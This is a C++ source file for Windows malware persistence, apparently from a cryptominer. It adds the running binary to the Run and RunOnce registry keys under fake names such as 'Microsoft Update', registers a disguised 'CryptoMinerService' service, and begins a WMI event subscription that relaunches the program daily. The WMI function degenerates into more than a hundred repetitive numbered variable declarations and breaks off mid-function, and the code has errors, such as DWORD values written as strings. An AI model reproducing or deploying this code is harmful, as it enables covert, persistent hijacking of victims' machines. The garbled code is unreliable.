
#include "persistence.h"
#include <iostream>
#include <windows.h>
#include <winreg.h>
#include <comdef.h>
#include <Wbemidl.h>
#include <fstream>
#include <string>

#pragma comment(lib, "wbemuuid.lib")

void Persistence::registryPersistence() {
    HKEY hKey;
    char path[MAX_PATH];
    GetModuleFileNameA(NULL, path, MAX_PATH);

    // Add to Run key
    if (RegOpenKeyExA(HKEY_CURRENT_USER, "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        RegSetValueExA(hKey, "Microsoft Update", 0, REG_SZ, (BYTE*)path, strlen(path) + 1);
        RegCloseKey(hKey);
    }

    // Add to RunOnce key
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        RegSetValueExA(hKey, "System Update", 0, REG_SZ, (BYTE*)path, strlen(path) + 1);
        RegCloseKey(hKey);
    }

    // Add to Services key
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SYSTEM\\CurrentControlSet\\Services", 0, KEY_CREATE_SUB_KEY, &hKey) == ERROR_SUCCESS) {
        HKEY hServiceKey;
        if (RegCreateKeyExA(hKey, "CryptoMinerService", 0, NULL, 0, KEY_SET_VALUE, NULL, &hServiceKey, NULL) == ERROR_SUCCESS) {
            RegSetValueExA(hServiceKey, "Description", 0, REG_SZ, (BYTE*)"Cryptographic Service", 23);
            RegSetValueExA(hServiceKey, "ImagePath", 0, REG_SZ, (BYTE*)path, strlen(path) + 1);
            RegSetValueExA(hServiceKey, "Start", 0, REG_DWORD, (BYTE*)"2", 4);
            RegSetValueExA(hServiceKey, "Type", 0, REG_DWORD, (BYTE*)"32", 4);
            RegCloseKey(hServiceKey);
        }
        RegCloseKey(hKey);
    }

    std::cout << "Registry persistence established" << std::endl;
}

void Persistence::wmiPersistence() {
    HRESULT hres;
    IWbemLocator *pLoc = NULL;
    IWbemServices *pSvc = NULL;
    IUnsecuredApartment *pUnsecApp = NULL;
    IUnknown *pStubUnk = NULL;

    // Initialize COM
    hres = CoInitializeEx(0, COINIT_APARTMENTTHREADED);
    if (FAILED(hres)) {
        std::cerr << "Failed to initialize COM library" << std::endl;
        return;
    }

    // Initialize Security
    hres = CoInitializeSecurity(
        NULL,
        -1,
        NULL,
        NULL,
        RPC_C_AUTHN_LEVEL_DEFAULT,
        RPC_C_IMP_LEVEL_IMPERSONATE,
        NULL,
        EOAC_NONE,
        NULL
    );
    if (FAILED(hres)) {
        std::cerr << "Failed to initialize security" << std::endl;
        CoUninitialize();
        return;
    }

    // Obtain the initial locator to WMI
    hres = CoCreateInstance(
        CLSID_WbemLocator,
        0,
        CLSCTX_INPROC_SERVER,
        IID_IWbemLocator,
        (LPVOID*)&pLoc
    );
    if (FAILED(hres)) {
        std::cerr << "Failed to create IWbemLocator object" << std::endl;
        CoUninitialize();
        return;
    }

    // Connect to WMI
    hres = pLoc->ConnectServer(
        _bstr_t(L"ROOT\\CIMV2"),
        NULL,
        NULL,
        0,
        NULL,
        0,
        0,
        &pSvc
    );
    if (FAILED(hres)) {
        std::cerr << "Could not connect to WMI" << std::endl;
        pLoc->Release();
        CoUninitialize();
        return;
    }

    // Set security levels on the proxy
    hres = CoSetProxyBlanket(
        pSvc,
        RPC_C_AUTHN_WINNT,
        RPC_C_AUTHZ_NONE,
        NULL,
        RPC_C_AUTHN_LEVEL_CALL,
        RPC_C_IMP_LEVEL_IMPERSONATE,
        NULL,
        EOAC_NONE
    );
    if (FAILED(hres)) {
        std::cerr << "Could not set proxy blanket" << std::endl;
        pSvc->Release();
        pLoc->Release();
        CoUninitialize();
        return;
    }

    // Create the WMI event consumer
    hres = CoCreateInstance(
        CLSID_UnsecuredApartment,
        NULL,
        CLSCTX_LOCAL_SERVER,
        IID_IUnsecuredApartment,
        (void**)&pUnsecApp
    );
    if (FAILED(hres)) {
        std::cerr << "Failed to create unsecured apartment" << std::endl;
        pSvc->Release();
        pLoc->Release();
        CoUninitialize();
        return;
    }

    // Create the event consumer script
    char path[MAX_PATH];
    GetModuleFileNameA(NULL, path, MAX_PATH);
    std::string script = "Set objShell = CreateObject(\"WScript.Shell\")\n";
    script += "objShell.Run \"" + std::string(path) + "\"";

    // Create the WMI event filter
    BSTR bstrQuery = SysAllocString(L"SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_LocalTime' AND TargetInstance.Hour = 0 AND TargetInstance.Minute = 0");
    if (bstrQuery) {
        IUnsecuredApartment *pUnsecApp = NULL;
        IUnknown *pStubUnk = NULL;
        IWbemClassObject *pSink = NULL;
        IWbemClassObject *pClass = NULL;
        IWbemClassObject *pIn = NULL;
        IWbemClassObject *pOut = NULL;
        IWbemClassObject *pEventSource = NULL;
        IWbemClassObject *pConsumer = NULL;
        IWbemClassObject *pFilter = NULL;
        IWbemClassObject *pBinding = NULL;
        IWbemClassObject *pConsumerClass = NULL;
        IWbemClassObject *pFilterClass = NULL;
        IWbemClassObject *pEventSourceClass = NULL;
        IWbemClassObject *pBindingClass = NULL;
        IWbemClassObject *pConsumerClassInstance = NULL;
        IWbemClassObject *pFilterClassInstance = NULL;
        IWbemClassObject *pEventSourceClassInstance = NULL;
        IWbemClassObject *pBindingClassInstance = NULL;
        IWbemClassObject *pConsumerClassInstance2 = NULL;
        IWbemClassObject *pFilterClassInstance2 = NULL;
        IWbemClassObject *pEventSourceClassInstance2 = NULL;
        IWbemClassObject *pBindingClassInstance2 = NULL;
        IWbemClassObject *pConsumerClassInstance3 = NULL;
        IWbemClassObject *pFilterClassInstance3 = NULL;
        IWbemClassObject *pEventSourceClassInstance3 = NULL;
        IWbemClassObject *pBindingClassInstance3 = NULL;
        IWbemClassObject *pConsumerClassInstance4 = NULL;
        IWbemClassObject *pFilterClassInstance4 = NULL;
        IWbemClassObject *pEventSourceClassInstance4 = NULL;
        IWbemClassObject *pBindingClassInstance4 = NULL;
        IWbemClassObject *pConsumerClassInstance5 = NULL;
        IWbemClassObject *pFilterClassInstance5 = NULL;
        IWbemClassObject *pEventSourceClassInstance5 = NULL;
        IWbemClassObject *pBindingClassInstance5 = NULL;
        IWbemClassObject *pConsumerClassInstance6 = NULL;
        IWbemClassObject *pFilterClassInstance6 = NULL;
        IWbemClassObject *pEventSourceClassInstance6 = NULL;
        IWbemClassObject *pBindingClassInstance6 = NULL;
        IWbemClassObject *pConsumerClassInstance7 = NULL;
        IWbemClassObject *pFilterClassInstance7 = NULL;
        IWbemClassObject *pEventSourceClassInstance7 = NULL;
        IWbemClassObject *pBindingClassInstance7 = NULL;
        IWbemClassObject *pConsumerClassInstance8 = NULL;
        IWbemClassObject *pFilterClassInstance8 = NULL;
        IWbemClassObject *pEventSourceClassInstance8 = NULL;
        IWbemClassObject *pBindingClassInstance8 = NULL;
        IWbemClassObject *pConsumerClassInstance9 = NULL;
        IWbemClassObject *pFilterClassInstance9 = NULL;
        IWbemClassObject *pEventSourceClassInstance9 = NULL;
        IWbemClassObject *pBindingClassInstance9 = NULL;
        IWbemClassObject *pConsumerClassInstance10 = NULL;
        IWbemClassObject *pFilterClassInstance10 = NULL;
        IWbemClassObject *pEventSourceClassInstance10 = NULL;
        IWbemClassObject *pBindingClassInstance10 = NULL;
        IWbemClassObject *pConsumerClassInstance11 = NULL;
        IWbemClassObject *pFilterClassInstance11 = NULL;
        IWbemClassObject *pEventSourceClassInstance11 = NULL;
        IWbemClassObject *pBindingClassInstance11 = NULL;
        IWbemClassObject *pConsumerClassInstance12 = NULL;
        IWbemClassObject *pFilterClassInstance12 = NULL;
        IWbemClassObject *pEventSourceClassInstance12 = NULL;
        IWbemClassObject *pBindingClassInstance12 = NULL;
        IWbemClassObject *pConsumerClassInstance13 = NULL;
        IWbemClassObject *pFilterClassInstance13 = NULL;
        IWbemClassObject *pEventSourceClassInstance13 = NULL;
        IWbemClassObject *pBindingClassInstance13 = NULL;
        IWbemClassObject *pConsumerClassInstance14 = NULL;
        IWbemClassObject *pFilterClassInstance14 = NULL;
        IWbemClassObject *pEventSourceClassInstance14 = NULL;
        IWbemClassObject *pBindingClassInstance14 = NULL;
        IWbemClassObject *pConsumerClassInstance15 = NULL;
        IWbemClassObject *pFilterClassInstance15 = NULL;
        IWbemClassObject *pEventSourceClassInstance15 = NULL;
        IWbemClassObject *pBindingClassInstance15 = NULL;
        IWbemClassObject *pConsumerClassInstance16 = NULL;
        IWbemClassObject *pFilterClassInstance16 = NULL;
        IWbemClassObject *pEventSourceClassInstance16 = NULL;
        IWbemClassObject *pBindingClassInstance16 = NULL;
        IWbemClassObject *pConsumerClassInstance17 = NULL;
        IWbemClassObject *pFilterClassInstance17 = NULL;
        IWbemClassObject *pEventSourceClassInstance17 = NULL;
        IWbemClassObject *pBindingClassInstance17 = NULL;
        IWbemClassObject *pConsumerClassInstance18 = NULL;
        IWbemClassObject *pFilterClassInstance18 = NULL;
        IWbemClassObject *pEventSourceClassInstance18 = NULL;
        IWbemClassObject *pBindingClassInstance18 = NULL;
        IWbemClassObject *pConsumerClassInstance19 = NULL;
        IWbemClassObject *pFilterClassInstance19 = NULL;
        IWbemClassObject *pEventSourceClassInstance19 = NULL;
        IWbemClassObject *pBindingClassInstance19 = NULL;
        IWbemClassObject *pConsumerClassInstance20 = NULL;
        IWbemClassObject *pFilterClassInstance20 = NULL;
        IWbemClassObject *pEventSourceClassInstance20 = NULL;
        IWbemClassObject *pBindingClassInstance20 = NULL;
        IWbemClassObject *pConsumerClassInstance21 = NULL;
        IWbemClassObject *pFilterClassInstance21 = NULL;
        IWbemClassObject *pEventSourceClassInstance21 = NULL;
        IWbemClassObject *pBindingClassInstance21 = NULL;
        IWbemClassObject *pConsumerClassInstance22 = NULL;
        IWbemClassObject *pFilterClassInstance22 = NULL;
        IWbemClassObject *pEventSourceClassInstance22 = NULL;
        IWbemClassObject *pBindingClassInstance22 = NULL;
        IWbemClassObject *pConsumerClassInstance23 = NULL;
        IWbemClassObject *pFilterClassInstance23 = NULL;
        IWbemClassObject *pEventSourceClassInstance23 = NULL;
        IWbemClassObject *pBindingClassInstance23 = NULL;
        IWbemClassObject *pConsumerClassInstance24 = NULL;
        IWbemClassObject *pFilterClassInstance24 = NULL;
        IWbemClassObject *pEventSourceClassInstance24 = NULL;
        IWbemClassObject *pBindingClassInstance24 = NULL;
        IWbemClassObject *pConsumerClassInstance25 = NULL;
        IWbemClassObject *pFilterClassInstance25 = NULL;
        IWbemClassObject *pEventSourceClassInstance25 = NULL;
        IWbemClassObject *pBindingClassInstance25 = NULL;
        IWbemClassObject *pConsumerClassInstance26 = NULL;
        IWbemClassObject *pFilterClassInstance26 = NULL;
        IWbemClassObject *pEventSourceClassInstance26 = NULL;
        IWbemClassObject *pBindingClassInstance26 = NULL;
        IWbemClassObject *pConsumerClassInstance27 = NULL;
        IWbemClassObject *pFilterClassInstance27 = NULL;
        IWbemClassObject *pEventSourceClassInstance27 = NULL;
        IWbemClassObject *pBindingClassInstance27 = NULL;
        IWbemClassObject *pConsumerClassInstance28 = NULL;
        IWbemClassObject *pFilterClassInstance28 = NULL;
        IWbemClassObject *pEventSourceClassInstance28 = NULL;
        IWbemClassObject *pBindingClassInstance28 = NULL;
        IWbemClassObject *pConsumerClassInstance29 = NULL;
        IWbemClassObject *pFilterClassInstance29 = NULL;
        IWbemClassObject *pEventSourceClassInstance29 = NULL;
        IWbemClassObject *pBindingClassInstance29 = NULL;
        IWbemClassObject *pConsumerClassInstance30 = NULL;
        IWbemClassObject *pFilterClassInstance30 = NULL;
        IWbemClassObject *pEventSourceClassInstance30 = NULL;
        IWbemClassObject *pBindingClassInstance30 = NULL;
        IWbemClassObject *pConsumerClassInstance31 = NULL;
        IWbemClassObject *pFilterClassInstance31 = NULL;
        IWbemClassObject *pEventSourceClassInstance31 = NULL;
        IWbemClassObject *pBindingClassInstance31 = NULL;
        IWbemClassObject *pConsumerClassInstance32 = NULL;
        IWbemClassObject *pFilterClassInstance32 = NULL;
        IWbemClassObject *pEventSourceClassInstance32 = NULL;
        IWbemClassObject *pBindingClassInstance32 = NULL;
        IWbemClassObject *pConsumerClassInstance33 = NULL;
        IWbemClassObject *pFilterClassInstance33 = NULL;
        IWbemClassObject *pEventSourceClassInstance33 = NULL;
        IWbemClassObject *pBindingClassInstance33 = NULL;
        IWbemClassObject *pConsumerClassInstance34 = NULL;
        IWbemClassObject *pFilterClassInstance34 = NULL;
        IWbemClassObject *pEventSourceClassInstance34 = NULL;
        IWbemClassObject *pBindingClassInstance34 = NULL;
        IWbemClassObject *pConsumerClassInstance35 = NULL;
        IWbemClassObject *pFilterClassInstance35 = NULL;
        IWbemClassObject *pEventSourceClassInstance35 = NULL;
        IWbemClassObject *pBindingClassInstance35 = NULL;
        IWbemClassObject *pConsumerClassInstance36 = NULL;
        IWbemClassObject *pFilterClassInstance36 = NULL;
        IWbemClassObject *pEventSourceClassInstance36 = NULL;
        IWbemClassObject *pBindingClassInstance36 = NULL;
        IWbemClassObject *pConsumerClassInstance37 = NULL;
        IWbemClassObject *pFilterClassInstance37 = NULL;
        IWbemClassObject *pEventSourceClassInstance37 = NULL;
        IWbemClassObject *pBindingClassInstance37 = NULL;
        IWbemClassObject *pConsumerClassInstance38 = NULL;
        IWbemClassObject *pFilterClassInstance38 = NULL;
        IWbemClassObject *pEventSourceClassInstance38 = NULL;
        IWbemClassObject *pBindingClassInstance38 = NULL;
        IWbemClassObject *pConsumerClassInstance39 = NULL;
        IWbemClassObject *pFilterClassInstance39 = NULL;
        IWbemClassObject *pEventSourceClassInstance39 = NULL;
        IWbemClassObject *pBindingClassInstance39 = NULL;
        IWbemClassObject *pConsumerClassInstance40 = NULL;
        IWbemClassObject *pFilterClassInstance40 = NULL;
        IWbemClassObject *pEventSourceClassInstance40 = NULL;
        IWbemClassObject *pBindingClassInstance40 = NULL;
        IWbemClassObject *pConsumerClassInstance41 = NULL;
        IWbemClassObject *pFilterClassInstance41 = NULL;
        IWbemClassObject *pEventSourceClassInstance41 = NULL;
        IWbemClassObject *pBindingClassInstance41 = NULL;
        IWbemClassObject *pConsumerClassInstance42 = NULL;
        IWbemClassObject *pFilterClassInstance42 = NULL;
        IWbemClassObject *pEventSourceClassInstance42 = NULL;
        IWbemClassObject *pBindingClassInstance42 = NULL;
        IWbemClassObject *pConsumerClassInstance43 = NULL;
        IWbemClassObject *pFilterClassInstance43 = NULL;
        IWbemClassObject *pEventSourceClassInstance43 = NULL;
        IWbemClassObject *pBindingClassInstance43 = NULL;
        IWbemClassObject *pConsumerClassInstance44 = NULL;
        IWbemClassObject *pFilterClassInstance44 = NULL;
        IWbemClassObject *pEventSourceClassInstance44 = NULL;
        IWbemClassObject *pBindingClassInstance44 = NULL;
        IWbemClassObject *pConsumerClassInstance45 = NULL;
        IWbemClassObject *pFilterClassInstance45 = NULL;
        IWbemClassObject *pEventSourceClassInstance45 = NULL;
        IWbemClassObject *pBindingClassInstance45 = NULL;
        IWbemClassObject *pConsumerClassInstance46 = NULL;
        IWbemClassObject *pFilterClassInstance46 = NULL;
        IWbemClassObject *pEventSourceClassInstance46 = NULL;
        IWbemClassObject *pBindingClassInstance46 = NULL;
        IWbemClassObject *pConsumerClassInstance47 = NULL;
        IWbemClassObject *pFilterClassInstance47 = NULL;
        IWbemClassObject *pEventSourceClassInstance47 = NULL;
        IWbemClassObject *pBindingClassInstance47 = NULL;
        IWbemClassObject *pConsumerClassInstance48 = NULL;
        IWbemClassObject *pFilterClassInstance48 = NULL;
        IWbemClassObject *pEventSourceClassInstance48 = NULL;
        IWbemClassObject *pBindingClassInstance48 = NULL;
        IWbemClassObject *pConsumerClassInstance49 = NULL;
        IWbemClassObject *pFilterClassInstance49 = NULL;
        IWbemClassObject *pEventSourceClassInstance49 = NULL;
        IWbemClassObject *pBindingClassInstance49 = NULL;
        IWbemClassObject *pConsumerClassInstance50 = NULL;
        IWbemClassObject *pFilterClassInstance50 = NULL;
        IWbemClassObject *pEventSourceClassInstance50 = NULL;
        IWbemClassObject *pBindingClassInstance50 = NULL;
        IWbemClassObject *pConsumerClassInstance51 = NULL;
        IWbemClassObject *pFilterClassInstance51 = NULL;
        IWbemClassObject *pEventSourceClassInstance51 = NULL;
        IWbemClassObject *pBindingClassInstance51 = NULL;
        IWbemClassObject *pConsumerClassInstance52 = NULL;
        IWbemClassObject *pFilterClassInstance52 = NULL;
        IWbemClassObject *pEventSourceClassInstance52 = NULL;
        IWbemClassObject *pBindingClassInstance52 = NULL;
        IWbemClassObject *pConsumerClassInstance53 = NULL;
        IWbemClassObject *pFilterClassInstance53 = NULL;
        IWbemClassObject *pEventSourceClassInstance53 = NULL;
        IWbemClassObject *pBindingClassInstance53 = NULL;
        IWbemClassObject *pConsumerClassInstance54 = NULL;
        IWbemClassObject *pFilterClassInstance54 = NULL;
        IWbemClassObject *pEventSourceClassInstance54 = NULL;
        IWbemClassObject *pBindingClassInstance54 = NULL;
        IWbemClassObject *pConsumerClassInstance55 = NULL;
        IWbemClassObject *pFilterClassInstance55 = NULL;
        IWbemClassObject *pEventSourceClassInstance55 = NULL;
        IWbemClassObject *pBindingClassInstance55 = NULL;
        IWbemClassObject *pConsumerClassInstance56 = NULL;
        IWbemClassObject *pFilterClassInstance56 = NULL;
        IWbemClassObject *pEventSourceClassInstance56 = NULL;
        IWbemClassObject *pBindingClassInstance56 = NULL;
        IWbemClassObject *pConsumerClassInstance57 = NULL;
        IWbemClassObject *pFilterClassInstance57 = NULL;
        IWbemClassObject *pEventSourceClassInstance57 = NULL;
        IWbemClassObject *pBindingClassInstance57 = NULL;
        IWbemClassObject *pConsumerClassInstance58 = NULL;
        IWbemClassObject *pFilterClassInstance58 = NULL;
        IWbemClassObject *pEventSourceClassInstance58 = NULL;
        IWbemClassObject *pBindingClassInstance58 = NULL;
        IWbemClassObject *pConsumerClassInstance59 = NULL;
        IWbemClassObject *pFilterClassInstance59 = NULL;
        IWbemClassObject *pEventSourceClassInstance59 = NULL;
        IWbemClassObject *pBindingClassInstance59 = NULL;
        IWbemClassObject *pConsumerClassInstance60 = NULL;
        IWbemClassObject *pFilterClassInstance60 = NULL;
        IWbemClassObject *pEventSourceClassInstance60 = NULL;
        IWbemClassObject *pBindingClassInstance60 = NULL;
        IWbemClassObject *pConsumerClassInstance61 = NULL;
        IWbemClassObject *pFilterClassInstance61 = NULL;
        IWbemClassObject *pEventSourceClassInstance61 = NULL;
        IWbemClassObject *pBindingClassInstance61 = NULL;
        IWbemClassObject *pConsumerClassInstance62 = NULL;
        IWbemClassObject *pFilterClassInstance62 = NULL;
        IWbemClassObject *pEventSourceClassInstance62 = NULL;
        IWbemClassObject *pBindingClassInstance62 = NULL;
        IWbemClassObject *pConsumerClassInstance63 = NULL;
        IWbemClassObject *pFilterClassInstance63 = NULL;
        IWbemClassObject *pEventSourceClassInstance63 = NULL;
        IWbemClassObject *pBindingClassInstance63 = NULL;
        IWbemClassObject *pConsumerClassInstance64 = NULL;
        IWbemClassObject *pFilterClassInstance64 = NULL;
        IWbemClassObject *pEventSourceClassInstance64 = NULL;
        IWbemClassObject *pBindingClassInstance64 = NULL;
        IWbemClassObject *pConsumerClassInstance65 = NULL;
        IWbemClassObject *pFilterClassInstance65 = NULL;
        IWbemClassObject *pEventSourceClassInstance65 = NULL;
        IWbemClassObject *pBindingClassInstance65 = NULL;
        IWbemClassObject *pConsumerClassInstance66 = NULL;
        IWbemClassObject *pFilterClassInstance66 = NULL;
        IWbemClassObject *pEventSourceClassInstance66 = NULL;
        IWbemClassObject *pBindingClassInstance66 = NULL;
        IWbemClassObject *pConsumerClassInstance67 = NULL;
        IWbemClassObject *pFilterClassInstance67 = NULL;
        IWbemClassObject *pEventSourceClassInstance67 = NULL;
        IWbemClassObject *pBindingClassInstance67 = NULL;
        IWbemClassObject *pConsumerClassInstance68 = NULL;
        IWbemClassObject *pFilterClassInstance68 = NULL;
        IWbemClassObject *pEventSourceClassInstance68 = NULL;
        IWbemClassObject *pBindingClassInstance68 = NULL;
        IWbemClassObject *pConsumerClassInstance69 = NULL;
        IWbemClassObject *pFilterClassInstance69 = NULL;
        IWbemClassObject *pEventSourceClassInstance69 = NULL;
        IWbemClassObject *pBindingClassInstance69 = NULL;
        IWbemClassObject *pConsumerClassInstance70 = NULL;
        IWbemClassObject *pFilterClassInstance70 = NULL;
        IWbemClassObject *pEventSourceClassInstance70 = NULL;
        IWbemClassObject *pBindingClassInstance70 = NULL;
        IWbemClassObject *pConsumerClassInstance71 = NULL;
        IWbemClassObject *pFilterClassInstance71 = NULL;
        IWbemClassObject *pEventSourceClassInstance71 = NULL;
        IWbemClassObject *pBindingClassInstance71 = NULL;
        IWbemClassObject *pConsumerClassInstance72 = NULL;
        IWbemClassObject *pFilterClassInstance72 = NULL;
        IWbemClassObject *pEventSourceClassInstance72 = NULL;
        IWbemClassObject *pBindingClassInstance72 = NULL;
        IWbemClassObject *pConsumerClassInstance73 = NULL;
        IWbemClassObject *pFilterClassInstance73 = NULL;
        IWbemClassObject *pEventSourceClassInstance73 = NULL;
        IWbemClassObject *pBindingClassInstance73 = NULL;
        IWbemClassObject *pConsumerClassInstance74 = NULL;
        IWbemClassObject *pFilterClassInstance74 = NULL;
        IWbemClassObject *pEventSourceClassInstance74 = NULL;
        IWbemClassObject *pBindingClassInstance74 = NULL;
        IWbemClassObject *pConsumerClassInstance75 = NULL;
        IWbemClassObject *pFilterClassInstance75 = NULL;
        IWbemClassObject *pEventSourceClassInstance75 = NULL;
        IWbemClassObject *pBindingClassInstance75 = NULL;
        IWbemClassObject *pConsumerClassInstance76 = NULL;
        IWbemClassObject *pFilterClassInstance76 = NULL;
        IWbemClassObject *pEventSourceClassInstance76 = NULL;
        IWbemClassObject *pBindingClassInstance76 = NULL;
        IWbemClassObject *pConsumerClassInstance77 = NULL;
        IWbemClassObject *pFilterClassInstance77 = NULL;
        IWbemClassObject *pEventSourceClassInstance77 = NULL;
        IWbemClassObject *pBindingClassInstance77 = NULL;
        IWbemClassObject *pConsumerClassInstance78 = NULL;
        IWbemClassObject *pFilterClassInstance78 = NULL;
        IWbemClassObject *pEventSourceClassInstance78 = NULL;
        IWbemClassObject *pBindingClassInstance78 = NULL;
        IWbemClassObject *pConsumerClassInstance79 = NULL;
        IWbemClassObject *pFilterClassInstance79 = NULL;
        IWbemClassObject *pEventSourceClassInstance79 = NULL;
        IWbemClassObject *pBindingClassInstance79 = NULL;
        IWbemClassObject *pConsumerClassInstance80 = NULL;
        IWbemClassObject *pFilterClassInstance80 = NULL;
        IWbemClassObject *pEventSourceClassInstance80 = NULL;
        IWbemClassObject *pBindingClassInstance80 = NULL;
        IWbemClassObject *pConsumerClassInstance81 = NULL;
        IWbemClassObject *pFilterClassInstance81 = NULL;
        IWbemClassObject *pEventSourceClassInstance81 = NULL;
        IWbemClassObject *pBindingClassInstance81 = NULL;
        IWbemClassObject *pConsumerClassInstance82 = NULL;
        IWbemClassObject *pFilterClassInstance82 = NULL;
        IWbemClassObject *pEventSourceClassInstance82 = NULL;
        IWbemClassObject *pBindingClassInstance82 = NULL;
        IWbemClassObject *pConsumerClassInstance83 = NULL;
        IWbemClassObject *pFilterClassInstance83 = NULL;
        IWbemClassObject *pEventSourceClassInstance83 = NULL;
        IWbemClassObject *pBindingClassInstance83 = NULL;
        IWbemClassObject *pConsumerClassInstance84 = NULL;
        IWbemClassObject *pFilterClassInstance84 = NULL;
        IWbemClassObject *pEventSourceClassInstance84 = NULL;
        IWbemClassObject *pBindingClassInstance84 = NULL;
        IWbemClassObject *pConsumerClassInstance85 = NULL;
        IWbemClassObject *pFilterClassInstance85 = NULL;
        IWbemClassObject *pEventSourceClassInstance85 = NULL;
        IWbemClassObject *pBindingClassInstance85 = NULL;
        IWbemClassObject *pConsumerClassInstance86 = NULL;
        IWbemClassObject *pFilterClassInstance86 = NULL;
        IWbemClassObject *pEventSourceClassInstance86 = NULL;
        IWbemClassObject *pBindingClassInstance86 = NULL;
        IWbemClassObject *pConsumerClassInstance87 = NULL;
        IWbemClassObject *pFilterClassInstance87 = NULL;
        IWbemClassObject *pEventSourceClassInstance87 = NULL;
        IWbemClassObject *pBindingClassInstance87 = NULL;
        IWbemClassObject *pConsumerClassInstance88 = NULL;
        IWbemClassObject *pFilterClassInstance88 = NULL;
        IWbemClassObject *pEventSourceClassInstance88 = NULL;
        IWbemClassObject *pBindingClassInstance88 = NULL;
        IWbemClassObject *pConsumerClassInstance89 = NULL;
        IWbemClassObject *pFilterClassInstance89 = NULL;
        IWbemClassObject *pEventSourceClassInstance89 = NULL;
        IWbemClassObject *pBindingClassInstance89 = NULL;
        IWbemClassObject *pConsumerClassInstance90 = NULL;
        IWbemClassObject *pFilterClassInstance90 = NULL;
        IWbemClassObject *pEventSourceClassInstance90 = NULL;
        IWbemClassObject *pBindingClassInstance90 = NULL;
        IWbemClassObject *pConsumerClassInstance91 = NULL;
        IWbemClassObject *pFilterClassInstance91 = NULL;
        IWbemClassObject *pEventSourceClassInstance91 = NULL;
        IWbemClassObject *pBindingClassInstance91 = NULL;
        IWbemClassObject *pConsumerClassInstance92 = NULL;
        IWbemClassObject *pFilterClassInstance92 = NULL;
        IWbemClassObject *pEventSourceClassInstance92 = NULL;
        IWbemClassObject *pBindingClassInstance92 = NULL;
        IWbemClassObject *pConsumerClassInstance93 = NULL;
        IWbemClassObject *pFilterClassInstance93 = NULL;
        IWbemClassObject *pEventSourceClassInstance93 = NULL;
        IWbemClassObject *pBindingClassInstance93 = NULL;
        IWbemClassObject *pConsumerClassInstance94 = NULL;
        IWbemClassObject *pFilterClassInstance94 = NULL;
        IWbemClassObject *pEventSourceClassInstance94 = NULL;
        IWbemClassObject *pBindingClassInstance94 = NULL;
        IWbemClassObject *pConsumerClassInstance95 = NULL;
        IWbemClassObject *pFilterClassInstance95 = NULL;
        IWbemClassObject *pEventSourceClassInstance95 = NULL;
        IWbemClassObject *pBindingClassInstance95 = NULL;
        IWbemClassObject *pConsumerClassInstance96 = NULL;
        IWbemClassObject *pFilterClassInstance96 = NULL;
        IWbemClassObject *pEventSourceClassInstance96 = NULL;
        IWbemClassObject *pBindingClassInstance96 = NULL;
        IWbemClassObject *pConsumerClassInstance97 = NULL;
        IWbemClassObject *pFilterClassInstance97 = NULL;
        IWbemClassObject *pEventSourceClassInstance97 = NULL;
        IWbemClassObject *pBindingClassInstance97 = NULL;
        IWbemClassObject *pConsumerClassInstance98 = NULL;
        IWbemClassObject *pFilterClassInstance98 = NULL;
        IWbemClassObject *pEventSourceClassInstance98 = NULL;
        IWbemClassObject *pBindingClassInstance98 = NULL;
        IWbemClassObject *pConsumerClassInstance99 = NULL;
        IWbemClassObject *pFilterClassInstance99 = NULL;
        IWbemClassObject *pEventSourceClassInstance99 = NULL;
        IWbemClassObject *pBindingClassInstance99 = NULL;
        IWbemClassObject *pConsumerClassInstance100 = NULL;
        IWbemClassObject *pFilterClassInstance100 = NULL;
        IWbemClassObject *pEventSourceClassInstance100 = NULL;
        IWbemClassObject *pBindingClassInstance100 = NULL;
        IWbemClassObject *pConsumerClassInstance101 = NULL;
        IWbemClassObject *pFilterClassInstance101 = NULL;
        IWbemClassObject *pEventSourceClassInstance101 = NULL;
        IWbemClassObject *pBindingClassInstance101 = NULL;
        IWbemClassObject *pConsumerClassInstance102 = NULL;
        IWbemClassObject *pFilterClassInstance102 = NULL;
        IWbemClassObject *pEventSourceClassInstance102 = NULL;
        IWbemClassObject *pBindingClassInstance102 = NULL;
        IWbemClassObject *pConsumerClassInstance103 = NULL;
        IWbemClassObject *pFilterClassInstance103 = NULL;
        IWbemClassObject *pEventSourceClassInstance103 = NULL;
        IWbemClassObject *pBindingClassInstance103 = NULL;
        IWbemClassObject *pConsumerClassInstance104 = NULL;
        IWbemClassObject *pFilterClassInstance104 = NULL;
        IWbemClassObject *pEventSourceClassInstance104 = NULL;
        IWbemClassObject *pBindingClassInstance104 = NULL;
        IWbemClassObject *pConsumerClassInstance105 = NULL;
        IWbemClassObject *pFilterClassInstance105 = NULL;
        IWbemClassObject *pEventSourceClassInstance105 = NULL;
        IWbemClassObject *pBindingClassInstance105 = NULL;
        IWbemClassObject *pConsumerClassInstance106 = NULL;
        IWbemClassObject *pFilterClassInstance106 = NULL;
        IWbemClassObject *pEventSourceClassInstance106 = NULL;
        IWbemClassObject *pBindingClassInstance106 = NULL;
        IWbemClassObject *pConsumerClassInstance107 = NULL;
        IWbemClassObject *pFilterClassInstance107 = NULL;
        IWbemClassObject *pEventSourceClassInstance107 = NULL;
        IWbemClassObject *pBindingClassInstance107 = NULL;
        IWbemClassObject *pConsumerClassInstance108 = NULL;
        IWbemClassObject *pFilterClassInstance108 = NULL;
        IWbemClassObject *pEventSourceClassInstance108 = NULL;
        IWbemClassObject *pBindingClassInstance108 = NULL;
        IWbemClassObject *pConsumerClassInstance109 = NULL;
        IWbemClassObject *pFilterClassInstance109 = NULL;
        IWbemClassObject *pEventSourceClassInstance109 = NULL;
        IWbemClassObject *pBindingClassInstance109 = NULL;
        IWbemClassObject *pConsumerClassInstance110 = NULL;
        IWbemClassObject *pFilterClassInstance110 = NULL;
        IWbemClassObject *pEventSourceClassInstance110 = NULL;
        IWbemClassObject *pBindingClassInstance110 = NULL;
        IWbemClassObject *pConsumerClassInstance111 = NULL;
        IWbemClassObject *pFilterClassInstance111 = NULL;
        IWbemClassObject *pEventSourceClassInstance111 = NULL;
        IWbemClassObject *pBindingClassInstance111 = NULL;
        IWbemClassObject *pConsumerClassInstance112 = NULL;
        IWbemClassObject *pFilterClassInstance112 = NULL;
